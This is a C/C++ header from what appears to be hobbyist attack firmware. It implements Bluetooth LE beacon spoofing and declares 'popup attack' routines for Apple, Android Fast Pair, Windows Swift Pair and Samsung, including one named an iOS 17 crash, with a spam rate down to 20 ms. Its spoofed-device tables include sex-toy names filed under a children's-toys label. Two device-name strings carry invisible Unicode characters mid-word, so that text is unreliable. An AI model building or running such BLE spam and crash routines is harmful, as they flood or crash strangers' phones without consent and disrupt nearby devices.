#ifndef BLE_FEATURES_H
#define BLE_FEATURES_H

// BLE 功能模块：蓝牙信标广播与蓝牙弹窗攻击
// 由 Beta 分支移植，独立成文件以便与主目录 WiFi 代码解耦

#include "BLEDevice.h"
// le_adv_set_param / GAP_PARAM_ADV_LOCAL_ADDR_TYPE 由 gap_adv.h 提供
#include "gap_adv.h"

// 前向声明：BLE 菜单项在定义之前引用这些处理函数
void bleHeadsetTest();
void blePopupMenu();
void blePlaceholderPage();
static void blePopupShowFastPairInfo();
void blePopupStart_iOS();
void blePopupStart_iOSActionModal();
void blePopupStart_iOS17Crash();
void blePopupStart_WindowsSwiftPair();
void blePopupStart_AndroidFastPair();
void blePopupStart_SamsungEasySetup();
void blePopupStart_XiaomiFastPair();
void blePopupStart_OnePlusFastPair();
void blePopupStart_HuaweiFastPair();
void blePopupStart_OppoFastPair();
void blePopupStart_RealmeFastPair();
void homeActionBleTest();
void homeActionBlePopupTest();

// ===== BLE helpers and actions =====
static bool ensureBleSafeToStart() {
  extern bool hs_sniffer_running;
  if (web_ui_active || web_test_active || hs_sniffer_running || deauthAttackRunning || beaconAttackRunning) {
    showModalMessage("请先停止WiFi/Web功能", "避免与蓝牙冲突");
    return false;
  }
  return true;
}

// ===== BLE Beacon Device Categories =====

// 定义缺失的 GAP_GATT_APPEARANCE 常量
#ifndef GAP_GATT_APPEARANCE_PHONE
#define GAP_GATT_APPEARANCE_PHONE 64
#endif
#ifndef GAP_GATT_APPEARANCE_WATCH
#define GAP_GATT_APPEARANCE_WATCH 192
#endif
#ifndef GAP_GATT_APPEARANCE_DISPLAY
#define GAP_GATT_APPEARANCE_DISPLAY 320
#endif
#ifndef GAP_GATT_APPEARANCE_HID_HEADSET
#define GAP_GATT_APPEARANCE_HID_HEADSET 896
#endif
#ifndef GAP_GATT_APPEARANCE_GENERIC_AUDIO
#define GAP_GATT_APPEARANCE_GENERIC_AUDIO 1024
#endif
#ifndef GAP_GATT_APPEARANCE_TABLET
#define GAP_GATT_APPEARANCE_TABLET 320
#endif
#ifndef GAP_GATT_APPEARANCE_GENERIC_COMPUTER
#define GAP_GATT_APPEARANCE_GENERIC_COMPUTER 128
#endif
#ifndef GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE
#define GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE 960
#endif
#ifndef GAP_GATT_APPEARANCE_VIDEO_DISPLAY
#define GAP_GATT_APPEARANCE_VIDEO_DISPLAY 320
#endif
#ifndef GAP_GATT_APPEARANCE_AUDIO_DEVICE
#define GAP_GATT_APPEARANCE_AUDIO_DEVICE 1024
#endif
#ifndef GAP_GATT_APPEARANCE_SENSOR
#define GAP_GATT_APPEARANCE_SENSOR 832
#endif
#ifndef GAP_GATT_APPEARANCE_GENERIC_TAG
#define GAP_GATT_APPEARANCE_GENERIC_TAG 576
#endif
#ifndef GAP_GATT_APPEARANCE_HEART_RATE_SENSOR
#define GAP_GATT_APPEARANCE_HEART_RATE_SENSOR 832
#endif
#ifndef GAP_GATT_APPEARANCE_BP_SENSOR
#define GAP_GATT_APPEARANCE_BP_SENSOR 832
#endif
#ifndef GAP_GATT_APPEARANCE_GLUCOSE_METER
#define GAP_GATT_APPEARANCE_GLUCOSE_METER 832
#endif
#ifndef GAP_GATT_APPEARANCE_CYCLING_SENSOR
#define GAP_GATT_APPEARANCE_CYCLING_SENSOR 832
#endif
#ifndef GAP_GATT_APPEARANCE_RUNNING_WALKING_SENSOR
#define GAP_GATT_APPEARANCE_RUNNING_WALKING_SENSOR 832
#endif
#ifndef GAP_GATT_APPEARANCE_THERMOMETER
#define GAP_GATT_APPEARANCE_THERMOMETER 832
#endif
#ifndef GAP_GATT_APPEARANCE_BEACON
#define GAP_GATT_APPEARANCE_BEACON 576
#endif
#ifndef GAP_GATT_APPEARANCE_LIGHT_SENSOR
#define GAP_GATT_APPEARANCE_LIGHT_SENSOR 832
#endif
#ifndef GAP_GATT_APPEARANCE_ALARM_CLOCK
#define GAP_GATT_APPEARANCE_ALARM_CLOCK 832
#endif

// BLE Appearance constants for mixed category (values per spec provided)
#ifndef BLE_APPEARANCE_UNKNOWN
#define BLE_APPEARANCE_UNKNOWN 0
#endif
#ifndef BLE_APPEARANCE_GENERIC_PHONE
#define BLE_APPEARANCE_GENERIC_PHONE 64
#endif
#ifndef BLE_APPEARANCE_GENERIC_COMPUTER
#define BLE_APPEARANCE_GENERIC_COMPUTER 128
#endif
#ifndef BLE_APPEARANCE_GENERIC_WATCH
#define BLE_APPEARANCE_GENERIC_WATCH 192
#endif
#ifndef BLE_APPEARANCE_WATCH_SPORTS_WATCH
#define BLE_APPEARANCE_WATCH_SPORTS_WATCH 193
#endif
#ifndef BLE_APPEARANCE_GENERIC_CLOCK
#define BLE_APPEARANCE_GENERIC_CLOCK 256
#endif
#ifndef BLE_APPEARANCE_GENERIC_DISPLAY
#define BLE_APPEARANCE_GENERIC_DISPLAY 320
#endif
#ifndef BLE_APPEARANCE_GENERIC_REMOTE_CONTROL
#define BLE_APPEARANCE_GENERIC_REMOTE_CONTROL 384
#endif
#ifndef BLE_APPEARANCE_GENERIC_EYE_GLASSES
#define BLE_APPEARANCE_GENERIC_EYE_GLASSES 448
#endif
#ifndef BLE_APPEARANCE_GENERIC_TAG
#define BLE_APPEARANCE_GENERIC_TAG 512
#endif
#ifndef BLE_APPEARANCE_GENERIC_KEYRING
#define BLE_APPEARANCE_GENERIC_KEYRING 576
#endif
#ifndef BLE_APPEARANCE_GENERIC_MEDIA_PLAYER
#define BLE_APPEARANCE_GENERIC_MEDIA_PLAYER 640
#endif
#ifndef BLE_APPEARANCE_GENERIC_BARCODE_SCANNER
#define BLE_APPEARANCE_GENERIC_BARCODE_SCANNER 704
#endif
#ifndef BLE_APPEARANCE_GENERIC_THERMOMETER
#define BLE_APPEARANCE_GENERIC_THERMOMETER 768
#endif
#ifndef BLE_APPEARANCE_THERMOMETER_EAR
#define BLE_APPEARANCE_THERMOMETER_EAR 769
#endif
#ifndef BLE_APPEARANCE_GENERIC_HEART_RATE_SENSOR
#define BLE_APPEARANCE_GENERIC_HEART_RATE_SENSOR 832
#endif
#ifndef BLE_APPEARANCE_HEART_RATE_SENSOR_HEART_RATE_BELT
#define BLE_APPEARANCE_HEART_RATE_SENSOR_HEART_RATE_BELT 833
#endif
#ifndef BLE_APPEARANCE_GENERIC_BLOOD_PRESSURE
#define BLE_APPEARANCE_GENERIC_BLOOD_PRESSURE 896
#endif
#ifndef BLE_APPEARANCE_BLOOD_PRESSURE_ARM
#define BLE_APPEARANCE_BLOOD_PRESSURE_ARM 897
#endif
#ifndef BLE_APPEARANCE_BLOOD_PRESSURE_WRIST
#define BLE_APPEARANCE_BLOOD_PRESSURE_WRIST 898
#endif
#ifndef BLE_APPEARANCE_GENERIC_HID
#define BLE_APPEARANCE_GENERIC_HID 960
#endif
#ifndef BLE_APPEARANCE_HID_KEYBOARD
#define BLE_APPEARANCE_HID_KEYBOARD 961
#endif
#ifndef BLE_APPEARANCE_HID_MOUSE
#define BLE_APPEARANCE_HID_MOUSE 962
#endif
#ifndef BLE_APPEARANCE_HID_JOYSTICK
#define BLE_APPEARANCE_HID_JOYSTICK 963
#endif
#ifndef BLE_APPEARANCE_HID_GAMEPAD
#define BLE_APPEARANCE_HID_GAMEPAD 964
#endif
#ifndef BLE_APPEARANCE_HID_DIGITIZERSUBTYPE
#define BLE_APPEARANCE_HID_DIGITIZERSUBTYPE 965
#endif
#ifndef BLE_APPEARANCE_HID_CARD_READER
#define BLE_APPEARANCE_HID_CARD_READER 966
#endif
#ifndef BLE_APPEARANCE_HID_DIGITAL_PEN
#define BLE_APPEARANCE_HID_DIGITAL_PEN 967
#endif
#ifndef BLE_APPEARANCE_HID_BARCODE
#define BLE_APPEARANCE_HID_BARCODE 968
#endif
#ifndef BLE_APPEARANCE_GENERIC_GLUCOSE_METER
#define BLE_APPEARANCE_GENERIC_GLUCOSE_METER 1024
#endif
#ifndef BLE_APPEARANCE_GENERIC_RUNNING_WALKING_SENSOR
#define BLE_APPEARANCE_GENERIC_RUNNING_WALKING_SENSOR 1088
#endif
#ifndef BLE_APPEARANCE_RUNNING_WALKING_SENSOR_IN_SHOE
#define BLE_APPEARANCE_RUNNING_WALKING_SENSOR_IN_SHOE 1089
#endif
#ifndef BLE_APPEARANCE_RUNNING_WALKING_SENSOR_ON_SHOE
#define BLE_APPEARANCE_RUNNING_WALKING_SENSOR_ON_SHOE 1090
#endif
#ifndef BLE_APPEARANCE_RUNNING_WALKING_SENSOR_ON_HIP
#define BLE_APPEARANCE_RUNNING_WALKING_SENSOR_ON_HIP 1091
#endif
#ifndef BLE_APPEARANCE_GENERIC_CYCLING
#define BLE_APPEARANCE_GENERIC_CYCLING 1152
#endif
#ifndef BLE_APPEARANCE_CYCLING_CYCLING_COMPUTER
#define BLE_APPEARANCE_CYCLING_CYCLING_COMPUTER 1153
#endif
#ifndef BLE_APPEARANCE_CYCLING_SPEED_SENSOR
#define BLE_APPEARANCE_CYCLING_SPEED_SENSOR 1154
#endif
#ifndef BLE_APPEARANCE_CYCLING_CADENCE_SENSOR
#define BLE_APPEARANCE_CYCLING_CADENCE_SENSOR 1155
#endif
#ifndef BLE_APPEARANCE_CYCLING_POWER_SENSOR
#define BLE_APPEARANCE_CYCLING_POWER_SENSOR 1156
#endif
#ifndef BLE_APPEARANCE_CYCLING_SPEED_CADENCE_SENSOR
#define BLE_APPEARANCE_CYCLING_SPEED_CADENCE_SENSOR 1157
#endif
#ifndef BLE_APPEARANCE_GENERIC_PULSE_OXIMETER
#define BLE_APPEARANCE_GENERIC_PULSE_OXIMETER 3136
#endif
#ifndef BLE_APPEARANCE_PULSE_OXIMETER_FINGERTIP
#define BLE_APPEARANCE_PULSE_OXIMETER_FINGERTIP 3137
#endif
#ifndef BLE_APPEARANCE_PULSE_OXIMETER_WRIST_WORN
#define BLE_APPEARANCE_PULSE_OXIMETER_WRIST_WORN 3138
#endif
#ifndef BLE_APPEARANCE_GENERIC_WEIGHT_SCALE
#define BLE_APPEARANCE_GENERIC_WEIGHT_SCALE 3200
#endif
#ifndef BLE_APPEARANCE_GENERIC_OUTDOOR_SPORTS_ACT
#define BLE_APPEARANCE_GENERIC_OUTDOOR_SPORTS_ACT 5184
#endif
#ifndef BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_DISP
#define BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_DISP 5185
#endif
#ifndef BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_AND_NAV_DISP
#define BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_AND_NAV_DISP 5186
#endif
#ifndef BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_POD
#define BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_POD 5187
#endif
#ifndef BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_AND_NAV_POD
#define BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_AND_NAV_POD 5188
#endif

#ifndef GAP_APPEARANCE_HID_KEYBOARD
#define GAP_APPEARANCE_HID_KEYBOARD 961
#endif
#ifndef GAP_GATT_APPEARANCE_HID_KEYBOARD
#define GAP_GATT_APPEARANCE_HID_KEYBOARD 961
#endif

// Additional Appearance subcategories used below
#ifndef GAP_APPEARANCE_HID_MOUSE
#define GAP_APPEARANCE_HID_MOUSE 962
#endif
#ifndef GAP_GATT_APPEARANCE_HID_MOUSE
#define GAP_GATT_APPEARANCE_HID_MOUSE 962
#endif

#ifndef GAP_APPEARANCE_HEADSET
#define GAP_APPEARANCE_HEADSET 1025
#endif
#ifndef GAP_GATT_APPEARANCE_HEADSET
#define GAP_GATT_APPEARANCE_HEADSET 1025
#endif

#ifndef GAP_APPEARANCE_HEADPHONES
#define GAP_APPEARANCE_HEADPHONES 1026
#endif
#ifndef GAP_GATT_APPEARANCE_HEADPHONES
#define GAP_GATT_APPEARANCE_HEADPHONES 1026
#endif

#ifndef GAP_APPEARANCE_EARBUD
#define GAP_APPEARANCE_EARBUD 1027
#endif
#ifndef GAP_GATT_APPEARANCE_EARBUD
#define GAP_GATT_APPEARANCE_EARBUD 1027
#endif

struct BleBeaconDevice {
  const char* name;
  uint16_t appearance;
  const char* service_uuid;
  uint16_t company_id;
};

// 苹果全家桶设备
static const BleBeaconDevice g_appleDevices[] = {
  {"iPhone 17 Pro Max",               GAP_GATT_APPEARANCE_PHONE,                   "180F", 0x004C},
  {"iPad Pro",                        GAP_GATT_APPEARANCE_TABLET,                  "180F", 0x004C},
  {"MacBook Pro",                     GAP_GATT_APPEARANCE_GENERIC_COMPUTER,        "180F", 0x004C},
  {"AirPods 4 Pro",                   GAP_APPEARANCE_EARBUD,                       "180F", 0x0941},
  {"AirPods Max",                     GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE,  "180F", 0x004C},
  {"Apple Watch Series 10",           GAP_GATT_APPEARANCE_WATCH,                   "180F", 0x004C},
  {"Apple Vision Pro",                GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE,  "180F", 0x004C},
  {"Apple TV 6 4K",                   GAP_GATT_APPEARANCE_VIDEO_DISPLAY,           "180F", 0x004C},
  {"HomePod mini",                    GAP_GATT_APPEARANCE_AUDIO_DEVICE,            "180F", 0x004C},
  {"Apple 妙控键盘",                   GAP_APPEARANCE_HID_KEYBOARD,                 "180F", 0x03C1},
  {"Apple 妙控鼠󠅧󠅧󠅧󠄞󠇖󠆇󠆐󠇕󠆀󠅽󠄞󠅤󠅟󠅠标",                   GAP_APPEARANCE_HID_MOUSE,                    "180F", 0x03C2},
  {"Apple Pencil",                    BLE_APPEARANCE_HID_DIGITAL_PEN,              "180F", 0x004C}
};
static const int g_appleDeviceCount = sizeof(g_appleDevices) / sizeof(g_appleDevices[0]);

// 小米全家桶设备
static const BleBeaconDevice g_xiaomiDevices[] = {
  {"Xiaomi 17 Pro Max",                GAP_GATT_APPEARANCE_PHONE,                   "180F", 0x038F},
  {"Redmi Note 1󠅧󠅧󠅧󠄞󠇖󠆇󠆐󠇕󠆀󠅽󠄞󠅤󠅟󠅠3",                    GAP_GATT_APPEARANCE_PHONE,                   "180F", 0x038F},
  {"Redmi Book 14",                    GAP_GATT_APPEARANCE_GENERIC_COMPUTER,        "180F", 0x038F},
  {"Redmi Buds 6",                     GAP_APPEARANCE_EARBUD,                       "180F", 0x0941},
  {"小米手环 9 Pro",                    GAP_GATT_APPEARANCE_WATCH,                   "180F", 0x038F},
  {"小米智能打印机",                    GAP_GATT_APPEARANCE_TABLET,                  "180F", 0x038F},
  {"小米无线键盘",                      GAP_APPEARANCE_HID_KEYBOARD,                 "180F", 0x03C1},
  {"小米无线鼠标",                      GAP_APPEARANCE_HID_MOUSE,                    "180F", 0x03C2},
  {"小米智能签字笔",                    BLE_APPEARANCE_HID_DIGITAL_PEN,              "180F", 0xFFFF},
  {"Xiaomi Watch S1",                  GAP_GATT_APPEARANCE_WATCH,                   "180F", 0x038F},
  {"Xiaomi SU7 Ultra",                 GAP_GATT_APPEARANCE_AUDIO_DEVICE,            "180F", 0x038F},
  {"Xiaomi Pad 7",                     GAP_GATT_APPEARANCE_TABLET,                  "180F", 0x038F},
  {"Xiaomi Smart Speaker",             GAP_GATT_APPEARANCE_AUDIO_DEVICE,            "180F", 0x038F},
  {"Xiaomi Smart Scale",               GAP_GATT_APPEARANCE_SENSOR,                  "180F", 0x038F}
};
static const int g_xiaomiDeviceCount = sizeof(g_xiaomiDevices) / sizeof(g_xiaomiDevices[0]);

// 儿童玩具设备
static const BleBeaconDevice g_toyDevices[] = {
  {"遥控按摩震动笔", BLE_APPEARANCE_HID_DIGITAL_PEN, "180F", 0xFFFF},
  {"按摩震动棒-A", GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE, "1812", 0xFFFF},
  {"郊狼电击理疗仪", GAP_GATT_APPEARANCE_WATCH, "180F", 0x038F},
  {"按摩震动棒-B", GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE, "1812", 0xFFFF},
  {"加热震动仙女棒", GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE, "1812", 0xFFFF},
  {"按摩震动棒-C", GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE, "1812", 0xFFFF}
};
static const int g_toyDeviceCount = sizeof(g_toyDevices) / sizeof(g_toyDevices[0]);

// 华为全家桶设备
static const BleBeaconDevice g_huaweiDevices[] = {
    {"HUAWEI Mate 70",              GAP_GATT_APPEARANCE_PHONE,                    "180F", 0x027D},
    {"HUAWEI MatePad",              GAP_GATT_APPEARANCE_TABLET,                   "180F", 0x027D},
    {"HUAWEI MateBook",             GAP_GATT_APPEARANCE_GENERIC_COMPUTER,         "180F", 0x027D},
    {"HUAWEI Earbuds",              GAP_APPEARANCE_EARBUD,                        "180F", 0x0941},
    {"HUAWEI Watch 4",              GAP_GATT_APPEARANCE_WATCH,                    "180F", 0x027D},
    {"HUAWEI Watch GT 5",           GAP_GATT_APPEARANCE_WATCH,                    "180F", 0x027D},
    {"Huawei AR Glasses",           GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE,   "180F", 0x027D},
    {"Huawei Smart Box",            GAP_GATT_APPEARANCE_VIDEO_DISPLAY,            "180F", 0x027D},
    {"Huawei Speaker",              GAP_GATT_APPEARANCE_AUDIO_DEVICE,             "180F", 0x027D},
    {"华为智能体重秤",               GAP_GATT_APPEARANCE_GENERIC_TAG,              "180F", 0x027D}
};
static const int g_huaweiDeviceCount = sizeof(g_huaweiDevices) / sizeof(g_huaweiDevices[0]);

// Google全家桶设备
static const BleBeaconDevice g_googleDevices[] = {
    {"Google Pixel Fold",              GAP_GATT_APPEARANCE_PHONE,                    "180F", 0x00E0},
    {"Google Pixel Tablet",            GAP_GATT_APPEARANCE_TABLET,                   "180F", 0x00E0},
    {"Chromebook",                     GAP_GATT_APPEARANCE_GENERIC_COMPUTER,         "180F", 0x00E0},
    {"Pixel Earbuds Buds",             GAP_APPEARANCE_EARBUD,                        "180F", 0x0941},
    {"Google Pixel Watch",             GAP_GATT_APPEARANCE_WATCH,                    "180F", 0x00E0},
    {"Google Glass AR",                GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE,   "180F", 0x00E0},
    {"Google TV",                      GAP_GATT_APPEARANCE_VIDEO_DISPLAY,            "180F", 0x00E0},
    {"Google Nest Speaker",            GAP_GATT_APPEARANCE_AUDIO_DEVICE,             "180F", 0x00E0},
    {"Google Nest Door",               GAP_GATT_APPEARANCE_GENERIC_TAG,              "180F", 0x00E0}
};
static const int g_googleDeviceCount = sizeof(g_googleDevices) / sizeof(g_googleDevices[0]);

// 全类型大杂烩（混合）
static const BleBeaconDevice g_mixedDevices[] = {
    {"[米家]智能眼镜",                     BLE_APPEARANCE_GENERIC_EYE_GLASSES,            "180F", 0xFFFF},
    {"[米家]运动手表",                     BLE_APPEARANCE_WATCH_SPORTS_WATCH,             "180F", 0xFFFF},
    {"[米家]智能手机",                     BLE_APPEARANCE_GENERIC_PHONE,                  "180F", 0xFFFF},
    {"[米家]平板电脑",                     BLE_APPEARANCE_GENERIC_COMPUTER,               "180F", 0xFFFF},
    {"[米家]遥控器",                       BLE_APPEARANCE_GENERIC_REMOTE_CONTROL,         "180F", 0xFFFF},
    {"[米家]标签",                         BLE_APPEARANCE_GENERIC_TAG,                    "180F", 0xFFFF},
    {"[米家]钥匙扣",                       BLE_APPEARANCE_GENERIC_KEYRING,                "180F", 0xFFFF},
    {"[米家]媒体播放器",                   BLE_APPEARANCE_GENERIC_MEDIA_PLAYER,           "180F", 0xFFFF},
    {"[米家]条码扫描枪",                   BLE_APPEARANCE_GENERIC_BARCODE_SCANNER,        "180F", 0xFFFF},
    {"[米家]体温计(耳温)",                 BLE_APPEARANCE_THERMOMETER_EAR,                "180F", 0xFFFF},
    {"[米家]心率带",                       BLE_APPEARANCE_HEART_RATE_SENSOR_HEART_RATE_BELT, "180F", 0xFFFF},
    {"[米家]血压计(上臂)",                 BLE_APPEARANCE_BLOOD_PRESSURE_ARM,             "180F", 0xFFFF},
    {"[米家]血压计(手腕)",                 BLE_APPEARANCE_BLOOD_PRESSURE_WRIST,           "180F", 0xFFFF},
    {"[米家]键盘",                         BLE_APPEARANCE_HID_KEYBOARD,                   "180F", 0xFFFF},
    {"[米家]鼠标",                         BLE_APPEARANCE_HID_MOUSE,                      "180F", 0xFFFF},
    {"[米家]游戏手柄",                     BLE_APPEARANCE_HID_GAMEPAD,                    "180F", 0xFFFF},
    {"[米家]操纵杆",                       BLE_APPEARANCE_HID_JOYSTICK,                   "180F", 0xFFFF},
    {"[米家]数位板",                       BLE_APPEARANCE_HID_DIGITIZERSUBTYPE,           "180F", 0xFFFF},
    {"[米家]读卡器",                       BLE_APPEARANCE_HID_CARD_READER,                "180F", 0xFFFF},
    {"[米家]数字笔",                       BLE_APPEARANCE_HID_DIGITAL_PEN,                "180F", 0xFFFF},
    {"[米家]条码扫描器(HID)",              BLE_APPEARANCE_HID_BARCODE,                    "180F", 0xFFFF},
    {"[米家]血糖仪",                       BLE_APPEARANCE_GENERIC_GLUCOSE_METER,          "180F", 0xFFFF},
    {"[米家]跑步传感器(鞋内)",             BLE_APPEARANCE_RUNNING_WALKING_SENSOR_IN_SHOE, "180F", 0xFFFF},
    {"[米家]跑步传感器(鞋上)",             BLE_APPEARANCE_RUNNING_WALKING_SENSOR_ON_SHOE, "180F", 0xFFFF},
    {"[米家]跑步传感器(腰部)",             BLE_APPEARANCE_RUNNING_WALKING_SENSOR_ON_HIP,  "180F", 0xFFFF},
    {"[米家]骑行码表",                     BLE_APPEARANCE_CYCLING_CYCLING_COMPUTER,       "180F", 0xFFFF},
    {"[米家]骑行速度传感器",               BLE_APPEARANCE_CYCLING_SPEED_SENSOR,           "180F", 0xFFFF},
    {"[米家]骑行踏频传感器",               BLE_APPEARANCE_CYCLING_CADENCE_SENSOR,         "180F", 0xFFFF},
    {"[米家]骑行功率计",                   BLE_APPEARANCE_CYCLING_POWER_SENSOR,           "180F", 0xFFFF},
    {"[米家]速度踏频一体",                 BLE_APPEARANCE_CYCLING_SPEED_CADENCE_SENSOR,   "180F", 0xFFFF},
    {"[米家]血氧仪(指夹)",                 BLE_APPEARANCE_PULSE_OXIMETER_FINGERTIP,       "180F", 0xFFFF},
    {"[米家]血氧仪(腕戴)",                 BLE_APPEARANCE_PULSE_OXIMETER_WRIST_WORN,      "180F", 0xFFFF},
    {"[米家]体重秤",                       BLE_APPEARANCE_GENERIC_WEIGHT_SCALE,           "180F", 0xFFFF},
    {"[米家]户外运动定位显示",             BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_DISP,    "180F", 0xFFFF},
    {"[米家]户外运动定位+导航显示",       BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_AND_NAV_DISP, "180F", 0xFFFF},
    {"[米家]户外运动定位POD",             BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_POD,     "180F", 0xFFFF},
    {"[米家]户外运动定位+导航POD",       BLE_APPEARANCE_OUTDOOR_SPORTS_ACT_LOC_AND_NAV_POD,  "180F", 0xFFFF}
};
static const int g_mixedDeviceCount = sizeof(g_mixedDevices) / sizeof(g_mixedDevices[0]);

// 罕见设备整合
static const BleBeaconDevice g_miscDevices[] = {
    {"Heart Rate Monitor",             GAP_GATT_APPEARANCE_HEART_RATE_SENSOR,         "180F", 0xFFFF},
    {"Blood Pressure Monitor",         GAP_GATT_APPEARANCE_BP_SENSOR,                 "180F", 0xFFFF},
    {"Glucose Meter",                  GAP_GATT_APPEARANCE_GLUCOSE_METER,             "180F", 0xFFFF},
    {"Cycling Speed",                  GAP_GATT_APPEARANCE_CYCLING_SENSOR,            "180F", 0xFFFF},
    {"Walking Sensor",                 GAP_GATT_APPEARANCE_RUNNING_WALKING_SENSOR,    "180F", 0xFFFF},
    {"Indoor Bike Sensor",             GAP_GATT_APPEARANCE_CYCLING_SENSOR,            "180F", 0xFFFF},
    {"外星科技体温计",                  GAP_GATT_APPEARANCE_THERMOMETER,                "180F", 0xFFFF},
    {"Generic Tag 智障标签",            GAP_GATT_APPEARANCE_GENERIC_TAG,               "180F", 0xFFFF},
    {"iBeacon",                        GAP_GATT_APPEARANCE_BEACON,                    "180F", 0xFFFF},
    {"智能光照传感器",                  GAP_GATT_APPEARANCE_LIGHT_SENSOR,              "180F", 0xFFFF},
    {"外星科技无线耳机",                GAP_APPEARANCE_HEADSET,                        "180F", 0x0942},
    {"高科技智能耳机",                  GAP_APPEARANCE_HEADPHONES,                     "180F", 0x0943 },
    {"Clock Device",                   GAP_GATT_APPEARANCE_ALARM_CLOCK,               "180F", 0xFFFF}
};
static const int g_miscDeviceCount = sizeof(g_miscDevices) / sizeof(g_miscDevices[0]);

// 设备类别枚举
enum BleDeviceCategory {
  BLE_CATEGORY_APPLE = 0,
  BLE_CATEGORY_XIAOMI = 1,
  BLE_CATEGORY_HUAWEI = 2,
  BLE_CATEGORY_GOOGLE = 3,
  BLE_CATEGORY_MIXED = 4,
  BLE_CATEGORY_MISC = 5,
  BLE_CATEGORY_TOY = 6
};

// ===== Generic BLE Menu System =====
typedef void (*BleMenuAction)();

struct BleMenuItem {
  const char* label;
  BleMenuAction action;
};

// 通用BLE菜单函数
void showGenericBleMenu(const char* title, const BleMenuItem* items, int itemCount);
static void drawGenericBleMenuBase(const BleMenuItem* items, int itemCount, int startIndex);
static void animateGenericBleMenu(int yFrom, int yTo, int rectHeight, const BleMenuItem* items, int itemCount, int startIndex);

// 前向声明
void bleBeaconDeviceMenu();
void bleBeaconBroadcast(BleDeviceCategory category);
void bleBeaconMixedAction();

// BLE信标设备类别回调函数
void bleBeaconAppleAction();
void bleBeaconXiaomiAction();
void bleBeaconToyAction();
void bleBeaconHuaweiAction();
void bleBeaconGoogleAction();
void bleBeaconMiscAction();

void homeActionBleTest() {
  if (!ensureBleSafeToStart()) return;
  stabilizeButtonState();
  bleBeaconDeviceMenu();
}

void homeActionBlePopupTest() {
  if (!ensureBleSafeToStart()) return;
  stabilizeButtonState();
  blePopupMenu();
}

// ===== BLE feature implementations (ported from backup) =====

// BLE popup rate control system
static int g_blePopupRateIndex = 2; // Default to 100ms (index 2)
static const int BLE_RATE_OPTIONS[] = {20, 50, 100, 200, 300, 400, 500}; // ms
static const int BLE_RATE_COUNT = sizeof(BLE_RATE_OPTIONS) / sizeof(BLE_RATE_OPTIONS[0]);

// BLE状态管理和资源冲突预防
static bool g_bleActiveAdvertising = false; // 跟踪BLE广播状态
static unsigned long g_lastBleActivity = 0; // 最后BLE活动时间
static bool g_bleResourcesInUse = false; // BLE资源使用标志

// Get current rate delay in ms
static int getBlePopupDelay() {
  return BLE_RATE_OPTIONS[g_blePopupRateIndex];
}

// 强化的BLE资源清理函数
static void performCompleteBleCleanup() {
  Serial.println("=== 开始强化BLE资源清理 ===");
  
  // 1. 标记BLE资源清理开始
  g_bleResourcesInUse = false;
  g_bleActiveAdvertising = false;
  
  // 2. 强制停止所有BLE广播
  if (BLE.configAdvert()) {
    Serial.println("停止BLE广播...");
    BLE.configAdvert()->stopAdv();
    delay(150); // 增加延时确保停止完成
  }
  
  // 3. 停止外设角色会重置内部状态，下次需完整重初始化；
  //    这里只停广播，保持外设角色与协议栈存活，便于下次直接复用。
  Serial.println("停止BLE外设广播...");
  delay(200);
  
  // 4. 保留 BT 协议栈不销毁。
  //    AmebaD 上 BLE.deinit() 之后无法可靠地重新初始化，
  //    表现为第二次进入蓝牙功能时 GAP 永远不 ready（首次正常）。
  //    这里只结束外设角色，协议栈留给下次复用。
  Serial.println("保留BLE协议栈供下次复用...");
  delay(200);
  
  // 5. 重置硬件状态
  Serial.println("重置硬件状态...");
  delay(200);
  
  // 6. 记录清理完成时间
  g_lastBleActivity = millis();
  
  Serial.println("BLE资源清理完成");
}


// Handle rate control UI and return true if rate changed
static bool handleBlePopupRateControl() {
  static unsigned long lastBleUpTime = 0, lastBleDownTime = 0;
  unsigned long now = millis();
  bool rateChanged = false;
  
  // Handle UP button - decrease delay (increase rate)
  if (digitalRead(BTN_UP) == LOW && (now - lastBleUpTime > 300)) {
    lastBleUpTime = now;
    if (g_blePopupRateIndex > 0) {
      g_blePopupRateIndex--;
      rateChanged = true;
    }
  }
  
  // Handle DOWN button - increase delay (decrease rate)  
  if (digitalRead(BTN_DOWN) == LOW && (now - lastBleDownTime > 300)) {
    lastBleDownTime = now;
    if (g_blePopupRateIndex < BLE_RATE_COUNT - 1) {
      g_blePopupRateIndex++;
      rateChanged = true;
    }
  }
  
  return rateChanged;
}

// Common BLE popup display with rate control
static void drawBlePopupDisplay(const char* title) {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  oledDrawCenteredLine(title, 12);
  String rateStr = "速率と延时: " + String(getBlePopupDelay()) + "ms";
  oledDrawCenteredLine(rateStr.c_str(), 28);
  oledDrawCenteredLine("UP/DOWN调节", 44);
  oledDrawCenteredLine("BACK 返回", 56);
  display.display();
}

// Common BLE popup rate control handler for main loop
static bool handleBlePopupMainLoop(const char* title, unsigned long& lastDisplayUpdate) {
  serviceWebDuringTask();
  if (g_taskStop) return true;
  if (g_displayReady && digitalRead(BTN_BACK) == LOW) { 
    delay(200); 
    return true; // Exit
  }
  
  // Handle rate control and update display only if rate changed
  bool rateChanged = handleBlePopupRateControl();
  unsigned long now = millis();
  // 减少刷新频率，避免闪烁：只在速率改变时刷新，或者每3秒刷新一次
  if (rateChanged || (now - lastDisplayUpdate > 3000)) {
